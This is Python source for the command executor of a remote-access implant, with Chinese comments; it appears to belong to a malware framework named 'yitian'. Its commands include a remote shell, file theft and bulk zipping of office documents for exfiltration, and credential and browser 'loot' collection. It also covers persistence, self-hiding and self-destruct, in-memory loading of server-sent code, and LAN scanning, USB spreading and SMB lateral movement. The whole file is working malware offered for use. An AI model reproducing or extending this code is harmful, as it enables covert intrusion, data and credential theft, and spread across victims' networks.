# -*- coding: utf-8 -*-
"""植入体命令执行器（自 agent.py 拆出，1.0.7）。"""
import io
import json
import os
import platform
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time

from . import ops
from .runtime import CHUNK, _render_help
from .identity import _iter_pids, _primary_ip, _username


class Executor:
    def __init__(self, cfg):
        self.cfg = cfg; self.cwd = os.getcwd()
        self.streams = {}; self.packs = {}          # 已加载能力包: name -> {"ns": dict, "cmds": [...]}

    # --------------------------------------------------------- 命令分派 --
    def run(self, cmd, args, emit):
        fn = getattr(self, "_cmd_" + cmd, None)
        if fn is None:
            # kernel 是 C# 载荷独有的。Python 版没有 Win32 API 那一层，
            # 报「未知命令」会让人以为是版本旧了，其实是架构上就没有。
            if cmd == "kernel":
                emit(("kernel 只有 C# 载荷有。Python 版走的是纯标准库，"
                      "没有 Win32 API 和驱动加载能力。\n"
                      "要用内核层功能，构建时选 cs 语言重新生成载荷。").encode(),
                     eof=True, status=3)
                return
            # 基础版只带核心命令；其余能力靠 extend 运行时注入。
            # 找不到时给出明确指引，而不是一句「未知命令」。
            hint = ""
            loaded = sorted(self.packs)
            if loaded:
                hint = "（已加载能力包: %s）" % ", ".join(loaded)
            else:
                hint = "（提示: 用 extend load=<包名> 扩展能力，packs 查看可用包）"
            emit(("未知命令: %s %s" % (cmd, hint)).encode(), eof=True, status=3)
            return
        try:
            fn(args, emit)
        except Exception as exc:
            emit(("错误: %s: %s" % (type(exc).__name__, exc)).encode(),
                 eof=True, status=3)

    # ------------------------------------------------------------- shell --
    def _cmd_shell(self, args, emit):
        line = args.get("cmd", "")
        if not line:
            emit(b"", eof=True)
            return
        timeout = int(args.get("timeout", 0) or 0)
        shell_exe = None
        if os.name == "nt":
            shell_exe = os.environ.get("COMSPEC", "cmd.exe")
            argv = [shell_exe, "/c", line]
        else:
            argv = ["/bin/sh", "-c", line]
        try:
            p = subprocess.Popen(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                 cwd=self.cwd, bufsize=0)
        except Exception as exc:
            emit(("启动失败: %s" % exc).encode(), eof=True, status=3)
            return
        __import__("yitian.implant.proc", fromlist=["pump_with_timeout"]).pump_with_timeout(self, p, emit, timeout)
        emit(b"", eof=True, status=0)

    def _pump(self, p, emit, timeout=0):
        start = time.time()
        while True:
            chunk = p.stdout.read(4096)
            if chunk:
                emit(chunk)
            else:
                if p.poll() is not None:
                    break
                time.sleep(0.05)
            if timeout and time.time() - start > timeout:
                try:
                    p.kill()
                except Exception:
                    pass
                emit("\n[超时终止]\n".encode())
                break

    # ---------------------------------------------------------- 文件系统 --
    def _cmd_ls(self, args, emit):
        path = args.get("path") or self.cwd
        lines = []
        try:
            for name in sorted(os.listdir(path)):
                fp = os.path.join(path, name)
                try:
                    st = os.stat(fp)
                    kind = "d" if os.path.isdir(fp) else "-"
                    lines.append("%s %10d %s  %s" %
                                 (kind, st.st_size,
                                  time.strftime("%Y-%m-%d %H:%M", time.localtime(st.st_mtime)),
                                  name))
                except OSError:
                    lines.append("?  ?  %s" % name)
        except Exception as exc:
            emit(("ls 失败: %s" % exc).encode(), eof=True, status=3)
            return
        emit(("\n".join(lines) + "\n").encode(), eof=True)

    def _cmd_pwd(self, args, emit):
        """回报当前工作目录。

        网页控制台的文件面板靠它把「.」换成绝对路径，否则面包屑
        只能显示一个点，操作员看不出自己在哪。
        """
        emit(self.cwd.encode("utf-8", "replace"), eof=True)

    def _cmd_cd(self, args, emit):
        path = args.get("path") or "."
        try:
            os.chdir(os.path.expanduser(path))
            self.cwd = os.getcwd()
            emit(self.cwd.encode(), eof=True)
        except Exception as exc:
            emit(("cd 失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_cat(self, args, emit):
        path = args.get("path")
        try:
            with open(path, "rb") as fh:
                while True:
                    chunk = fh.read(CHUNK)
                    if not chunk:
                        break
                    emit(chunk)
            emit(b"", eof=True)
        except Exception as exc:
            emit(("读取失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_upload(self, args, emit):
        path = args.get("path")
        data = args.get("data", b"")
        if isinstance(data, str):
            data = data.encode("latin-1")
        try:
            os.makedirs(os.path.dirname(os.path.abspath(path)) or ".", exist_ok=True)
            with open(path, "wb") as fh:
                fh.write(data)
            emit(("已写入 %s (%d 字节)" % (path, len(data))).encode(), eof=True)
        except Exception as exc:
            emit(("上传失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_download(self, args, emit):
        path = args.get("path")
        try:
            total = os.path.getsize(path)
            emit(json.dumps({"name": os.path.basename(path), "size": total}).encode() + b"\n")
            with open(path, "rb") as fh:
                while True:
                    chunk = fh.read(CHUNK)
                    if not chunk:
                        break
                    emit(chunk)
            emit(b"", eof=True)
        except Exception as exc:
            emit(("下载失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_rm(self, args, emit):
        path = args.get("path")
        try:
            if os.path.isdir(path) and not os.path.islink(path):
                shutil.rmtree(path)
            else:
                os.remove(path)
            emit("已删除".encode(), eof=True)
        except Exception as exc:
            emit(("删除失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_mkdir(self, args, emit):
        try:
            os.makedirs(args.get("path"), exist_ok=True)
            emit("已创建".encode(), eof=True)
        except Exception as exc:
            emit(("创建失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_grab(self, args, emit):
        """按 glob 打包匹配文件成 zip，只回传 zip 路径。

        为什么不直接回传内容：一次 download 只能传一个文件，批量收集
        若逐个拉取，在 HTTP beacon 模式下每个文件都要等一个完整 sleep
        周期，几十个文件就是几十分钟。打包成单个 zip 后只需一次往返。

        args:
            patterns  分号分隔的 glob，如 "*.docx;*.xlsx;*.pdf"
            root      搜索根目录，默认当前工作目录
            max_mb    打包体积上限，默认 50
            depth     最大递归深度，默认 6
        """
        import fnmatch
        import zipfile
        import tempfile

        raw = str(args.get("patterns") or "*.txt;*.doc;*.docx;*.xls;*.xlsx;*.pdf")
        pats = [p.strip().lower() for p in raw.split(";") if p.strip()]
        root = args.get("root") or self.cwd
        max_bytes = int(float(args.get("max_mb") or 50) * 1048576)
        max_depth = int(args.get("depth") or 6)

        # 这些目录永远跳过：系统目录、包缓存、回收站，进去只会浪费时间
        skip_dirs = {
            "windows", "windows.old", "$recycle.bin", "system volume information",
            "node_modules", "__pycache__", ".git", "appdata\\local\\temp",
            "program files", "program files (x86)",
        }

        if not os.path.isdir(root):
            emit(("根目录不存在: %s" % root).encode(), eof=True, status=3)
            return

        base_depth = root.rstrip("\\/").count(os.sep)
        hits = []
        total = 0
        truncated = False

        for dirpath, dirnames, filenames in os.walk(root, onerror=lambda e: None):
            if truncated:
                break
            depth = dirpath.count(os.sep) - base_depth
            if depth >= max_depth:
                dirnames[:] = []
                continue
            # 就地裁剪，避免 os.walk 继续深入
            dirnames[:] = [d for d in dirnames
                           if d.lower() not in skip_dirs and not d.startswith(".")]
            for fn in filenames:
                low = fn.lower()
                if not any(fnmatch.fnmatch(low, p) for p in pats):
                    continue
                fp = os.path.join(dirpath, fn)
                try:
                    sz = os.path.getsize(fp)
                except OSError:
                    continue
                if sz == 0 or sz > 64 * 1048576:
                    continue          # 空文件无意义，超大文件单独 download
                if total + sz > max_bytes:
                    truncated = True
                    break
                hits.append((fp, sz))
                total += sz

        if not hits:
            emit(("未找到匹配 %s 的文件（root=%s）" % (raw, root)).encode(),
                 eof=True, status=3)
            return

        out = os.path.join(tempfile.gettempdir(),
                           "yj_grab_%d.zip" % int(time.time()))
        count = 0
        try:
            with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED, compresslevel=6) as zf:
                for fp, _sz in hits:
                    # 用相对路径入包，保留目录结构，方便服务端还原现场
                    try:
                        arc = os.path.relpath(fp, root)
                    except ValueError:
                        arc = os.path.basename(fp)
                    try:
                        zf.write(fp, arc)
                        count += 1
                    except Exception:
                        continue
        except Exception as exc:
            emit(("打包失败: %s" % exc).encode(), eof=True, status=3)
            return

        packed = os.path.getsize(out)
        info = {
            "zip": out,
            "count": count,
            "bytes": packed,
            "scanned": len(hits),
            "truncated": truncated,
            "root": root,
            "patterns": raw,
        }
        emit((json.dumps(info, ensure_ascii=False) + "\n").encode(), eof=True)

    # ------------------------------------------------------------- 侦察 --
    def _cmd_ps(self, args, emit):
        lines = []
        try:
            if os.name == "nt":
                out = subprocess.check_output(["tasklist", "/fo", "csv", "/nh"],
                                              stderr=subprocess.DEVNULL)
                lines.append(out.decode("gbk", "replace"))
            else:
                out = subprocess.check_output(["ps", "aux"], stderr=subprocess.DEVNULL)
                lines.append(out.decode("utf-8", "replace"))
        except Exception:
            for pid in _iter_pids():
                lines.append("%d" % pid)
        emit("\n".join(lines).encode(), eof=True)

    def _cmd_sysinfo(self, args, emit):
        info = {
            "hostname": socket.gethostname(),
            "username": _username(),
            "os": platform.system() + " " + platform.release(),
            "arch": platform.machine(),
            "pid": os.getpid(),
            "python": sys.version.split()[0],
            "cwd": self.cwd,
            "ip": _primary_ip(),
            "cpu": platform.processor(),
        }
        emit(json.dumps(info, ensure_ascii=False, indent=2).encode(), eof=True)

    def _cmd_env(self, args, emit):
        emit(json.dumps(dict(os.environ), ensure_ascii=False, indent=2).encode(), eof=True)

    def _cmd_screenshot(self, args, emit):
        try:
            from PIL import ImageGrab
            img = ImageGrab.grab()
            buf = io.BytesIO()
            img.save(buf, format="PNG")
            emit(buf.getvalue(), eof=True)
        except Exception as exc:
            emit(("截屏不可用: %s" % exc).encode(), eof=True, status=3)

    # ------------------------------------------------------------- 控制 --
    def _cmd_help(self, args, emit):
        topic = (args.get("topic") or "").strip(); emit(_render_help(topic).encode(), eof=True)

    def _cmd_profile(self, args, emit):
        from .envprobe import collect; emit(json.dumps(collect(), ensure_ascii=False).encode(), eof=True)

    def _cmd_sleep(self, args, emit):
        from .hotcfg import cmd_sleep as _sleep_cmd
        emit(json.dumps(_sleep_cmd(getattr(self, "_agent", None), args)).encode(), eof=True)

    def _cmd_selfdestruct(self, args, emit):
        try:
            report = ops.self_destruct(remove_self=bool(args.get("keep", False)) is False)
        except Exception as exc:
            report = ["自毁异常: %s" % exc]
        emit(("自毁完成:\n  " + "\n  ".join(report) + "\n").encode(), eof=True)
        threading.Timer(0.5, lambda: os._exit(0)).start()

    def _cmd_kill(self, args, emit):
        emit(b"bye", eof=True)
        threading.Timer(0.5, lambda: os._exit(0)).start()

    def _cmd_persist(self, args, emit):
        method = args.get("method", "auto")
        try:
            msg = ops.persist(method)
            emit(msg.encode(), eof=True)
        except Exception as exc:
            emit(("持久化失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_evtpersist(self, args, emit):
        # action=add|del|list，trigger=boot|logon|power|net|usb|rdp|process|all
        try:
            msg, ok = ops.evt_persist(
                action=(args.get("action") or "list").lower(),
                trigger=(args.get("trigger") or "").lower(),
                cmdline=args.get("path") or None,
                ru=args.get("ru") or None,
            )
            emit((msg + "\n").encode(), eof=True, status=0 if ok else 3)
        except Exception as exc:
            emit(("事件驻留失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_unpersist(self, args, emit):
        try:
            done, failed = ops.unpersist()
            msg = "已清除: " + (", ".join(done) if done else "无")
            if failed:
                # 残留必须让操作员看见。早期实现把所有条目无条件从痕迹里
                # 抹掉，删失败也报「已清除」，机器上留个谁都清不掉的自启动。
                msg += "\n残留(需手动处理): " + "; ".join(failed)
            emit((msg + "\n").encode(), eof=True,
                 status=3 if failed else 0)
        except Exception as exc:
            emit(("清除失败: %s" % exc).encode(), eof=True, status=3)

    # ------------------------------------------------------------- 隐蔽 --
    def _cmd_hide(self, args, emit):
        try:
            dst, notes = ops.hide_and_relocate(args.get("dir") or None)
            emit(("隐藏完成 -> %s\n  %s\n" % (dst, "\n  ".join(notes))).encode(),
                 eof=True)
        except Exception as exc:
            emit(("隐藏失败: %s" % exc).encode(), eof=True, status=3)

    def _cmd_loot(self, args, emit):
        # what=all|session|cred|dpapi|rdp|firefox
        try:
            import post
            msg = post.loot(
                what=(args.get("what") or "all"),
                session=args.get("session") or 0,
                dest=args.get("dest") or 0,
                show=(args.get("show") or "").lower() in ("1", "true", "yes"),
            )
            emit(msg.encode(), eof=True)
        except Exception as exc:
            emit(("后渗透失败: %s: %s" % (type(exc).__name__, exc)).encode(),
                 eof=True, status=3)

    def _cmd_packinfo(self, args, emit):
        exe, self_path = ops._self_paths()
        info = {
            "argv0": self_path,
            "raw_argv0": os.path.abspath(sys.argv[0]) if sys.argv else "",
            "exe": exe,
            "frozen": bool(getattr(sys, "frozen", False)),
            "packed": bool(self.cfg.get("packed")),
            "build_id": self.cfg.get("build_id", "")[:16],
            "transport": self.cfg.get("transport"),
            "mode": self.cfg.get("mode"),
            "sleep": self.cfg.get("sleep"),
            "jitter": self.cfg.get("jitter"),
            "persisted": os.path.exists(ops._PERSIST_MARKS),
            "persist_marks": ops._load_marks(),
            "python": sys.version.split()[0],
            "lite": bool(self.cfg.get("lite")),
            "packs": sorted(self.packs),
            "base_cmds": sorted(
                n[5:] for n in dir(self) if n.startswith("_cmd_")),
        }
        emit(json.dumps(info, ensure_ascii=False, indent=2).encode(), eof=True)

    # --------------------------------------------------------- 能力扩展 --
    def _cmd_extend(self, args, emit):
        """运行时加载能力包，把新命令注入 Executor。

        args: load=<包名> src=<lzma压缩源码>
        服务端在 /api/extend 里把包源码压缩后随任务下发，
        植入体解压 -> compile -> exec 到独立命名空间 -> 注册命令。
        磁盘上不留任何文件，卸载时直接从 __dict__ 摘掉。
        """
        action = (args.get("action") or "load").lower()
        name = (args.get("name") or "").strip().lower()

        if action == "list":
            if not self.packs:
                emit("未加载任何能力包\n".encode(), eof=True)
            else:
                lines = []
                for n, info in sorted(self.packs.items()):
                    lines.append("%-10s %s" % (n, ",".join(info["cmds"])))
                emit(("\n".join(lines) + "\n").encode(), eof=True)
            return

        if action == "unload":
            if name not in self.packs:
                emit(("未加载: %s\n" % name).encode(), eof=True, status=3)
                return
            cmds = self.packs.pop(name)["cmds"]
            for c in cmds:
                self.__dict__.pop("_cmd_" + c, None)
            emit(("已卸载 %s，移除命令: %s\n" % (name, ", ".join(cmds))).encode(),
                 eof=True)
            return

        # ---- load ----
        blob = args.get("src")
        if not blob:
            emit("缺少 src（能力包源码）\n".encode(), eof=True, status=3)
            return
        if isinstance(blob, str):
            blob = blob.encode("latin-1")

        try:
            import lzma as _lzma
            src = _lzma.decompress(blob).decode("utf-8")
        except Exception:
            try:
                src = blob.decode("utf-8")
            except Exception as exc:
                emit(("解压失败: %s\n" % exc).encode(), eof=True, status=3)
                return

        try:
            code = compile(src, "<pack:%s>" % (name or "?"), "exec")
            ns = {"__name__": "yj_pack_" + (name or "anon"), "__builtins__": __builtins__}
            exec(code, ns)
        except Exception as exc:
            emit(("编译/执行失败: %s: %s\n" % (type(exc).__name__, exc)).encode(),
                 eof=True, status=3)
            return

        table = ns.get("COMMANDS") or {}
        if not isinstance(table, dict) or not table:
            emit("包内未定义 COMMANDS\n".encode(), eof=True, status=3)
            return

        registered = []
        for cname, fn in table.items():
            if not callable(fn):
                continue

            def make(f, self_=self):
                def wrapper(a, e):
                    # 能力包里的函数写的是 emit(b"...")，不带 eof，
                    # 若原样透传，任务在服务端永远停在 status=1（运行中），
                    # 操作端会一直等到超时。这里包一层：函数返回后补发 eof。
                    state = {"done": False}

                    def emit2(data, eof=False, status=0):
                        if eof:
                            state["done"] = True
                        return e(data, eof=eof, status=status)

                    try:
                        f(self_, a, emit2)
                    except Exception as exc:
                        if not state["done"]:
                            state["done"] = True
                            e(("能力包 %s 执行异常: %s: %s"
                               % (getattr(f, "__name__", "?"),
                                  type(exc).__name__, exc)).encode(),
                              eof=True, status=3)
                        return
                    if not state["done"]:
                        e(b"", eof=True)
                return wrapper

            setattr(self, "_cmd_" + cname, make(fn))
            registered.append(cname)

        self.packs[name or "anon"] = {"ns": ns, "cmds": registered}
        emit(("已加载 %s：%s\n" % (name or "anon", ", ".join(sorted(registered)))).encode(),
             eof=True)

    def _cmd_packs(self, args, emit):
        if not self.packs:
            emit("未加载任何能力包。用 extend action=load name=<包名> 加载。\n".encode(),
                 eof=True)
            return
        lines = []
        for n, info in sorted(self.packs.items()):
            lines.append("%-10s %s" % (n, ", ".join(info["cmds"])))
        emit(("\n".join(lines) + "\n").encode(), eof=True)


    # ------------------------------------------------------------- 传播 --
    def _cmd_spread(self, args, emit):
        mode = (args.get("mode") or "lan").lower()
        if mode == "lan":
            cidr = args.get("cidr") or None
            timeout = float(args.get("timeout") or 0.6)
            res = ops.lan_scan(cidr=cidr, timeout=timeout)
            lines = ["本机 %s  网段 %s  存活 %d 台"
                     % (res["local_ip"], res["segment"], len(res["hosts"])), ""]
            for h in res["hosts"]:
                lines.append("%-15s  开放: %s"
                             % (h["ip"], ",".join(str(p) for p in h["ports"])))
            emit(("\n".join(lines) + "\n").encode(), eof=True)
            return
        if mode == "usb":
            msg = ops.usb_spread(poll=int(args.get("poll") or 30))
            emit((msg + "\n").encode(), eof=True)
            return
        if mode == "smb":
            host = args.get("host")
            if not host:
                emit("缺少 host=<IP>\n".encode(), eof=True, status=3)
                return
            res = ops.smb_lateral(host, user=args.get("user", ""),
                                  password=args.get("pass", ""),
                                  payload=args.get("payload") or None,
                                  share=args.get("share") or "ADMIN$")
            lines = ["SMB 横向 %s -> %s" % (host, "成功" if res["ok"] else "失败")]
            for name, rc, out in res["steps"]:
                lines.append("  [%s] rc=%s %s" % (name, rc, out))
            emit(("\n".join(lines) + "\n").encode(), eof=True,
                 status=0 if res["ok"] else 3)
            return
        emit(("未知 spread 模式: %s（可用 lan / usb / smb）\n" % mode).encode(),
             eof=True, status=3)
